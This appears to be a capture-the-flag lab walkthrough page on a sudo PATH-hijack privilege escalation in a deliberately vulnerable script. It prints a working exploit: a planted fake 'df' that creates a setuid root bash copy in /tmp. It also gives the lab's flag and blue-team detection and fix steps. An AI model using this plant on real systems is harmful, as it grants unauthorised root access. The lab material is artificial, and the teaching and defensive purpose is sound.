# C04 · Station C — Sudo wrapper · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Previous:** [[C04-Station-B-Cron-PATH]] · **Next:** [[C04-Station-D-Service-PATH]]
> **Host:** `hollow-ops-01` (`target-path`)
> **Target:** `/opt/admin/disk-check.sh`
> **In one line:** sudo's `secure_path` throws away your `PATH`. The script then sets its own, with a writable directory first, and calls `df`.

---

## 1. Mission brief

Ops let you run one disk check through sudo. The script is root-owned and you cannot edit it. Read it anyway. The `PATH` it exports is the bug.

## 2. Recon

```bash
labuser1@target-path:~$ sudo -l
User labuser1 may run the following commands on target-path:
    (ALL) NOPASSWD: /opt/admin/disk-check.sh
Matching Defaults entries for labuser1 on target-path:
    env_reset, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

```bash
ls -l /opt/admin/disk-check.sh
cat /opt/admin/disk-check.sh
ls -ld /opt/admin/bin
```

The script is mode `0755`, owned by root. You cannot change it. It contains:

```bash
export PATH="/opt/admin/bin:/usr/bin:/bin"
df -h /
```

`/opt/admin/bin` is mode `0777` and empty.

## 3. The flaw

`secure_path` replaces your shell's `PATH` when sudo starts the script. The script then assigns `PATH` again. The first directory of that new list is one you can write, and the next command is the short name `df`.

## 4. The exploit — see it first

```mermaid
flowchart LR
    A["<b>sudo -l</b><br/>NOPASSWD disk-check.sh"] --> B["<b>Script sets PATH</b><br/>/opt/admin/bin first<br/>then calls df"]
    B --> C["<b>Your df</b><br/>in that directory"]
    C --> D["<b>uid=0</b><br/>/tmp/rb -p"]
    classDef enum fill:#2980b9,stroke:#3498db,stroke-width:3px,color:#ffffff
    classDef attack fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    classDef root fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
    class A enum
    class B,C attack
    class D root
```

```bash
cat > /opt/admin/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /opt/admin/bin/df
sudo /opt/admin/disk-check.sh
/tmp/rb -p
id
cat /root/flag.txt
```

`R2R{p4th_is_searched_left_to_right}`

## 5. Why it works

| Step | Who | What |
|---|---|---|
| 1 | you | create an executable named `df` in `/opt/admin/bin` |
| 2 | sudo | runs `/opt/admin/disk-check.sh` as root, because the rule names that file |
| 3 | the script | `export PATH="/opt/admin/bin:/usr/bin:/bin"` |
| 4 | bash | searches that list for `df` and runs yours |
| 5 | your `df` | already root, so the bash it copies is root |

You never needed sudo to keep your own `PATH`. The script built the dangerous one.

## 6. Pitfalls

- Editing `disk-check.sh` fails. It is not writable. The plant goes in `/opt/admin/bin`.
- A `df` that is not executable is skipped. `chmod +x` is part of the exploit.
- Putting the fake `df` in `/tmp` and exporting `PATH` in your own shell does nothing. `secure_path` drops that, and the script overwrites `PATH` anyway.

## 7. Blue team: detect

```bash
grep -n PATH /opt/admin/disk-check.sh
find /opt/admin/bin -type f -ls
```

A sudo script that assigns `PATH` to a mode `0777` directory is the finding.

## 8. Blue team: fix

```bash
# in the script, call the real binary and delete the export
/usr/bin/df -h /
chmod 755 /opt/admin/bin
chown root:root /opt/admin/bin
```

Keep `secure_path`. It is doing its job. The script is undoing it.

## 9. What you learned

`secure_path` protects the environment sudo starts with. It does not protect a `PATH` the allowed program sets afterwards. Next, the same lookup on a service clock: [[C04-Station-D-Service-PATH]].
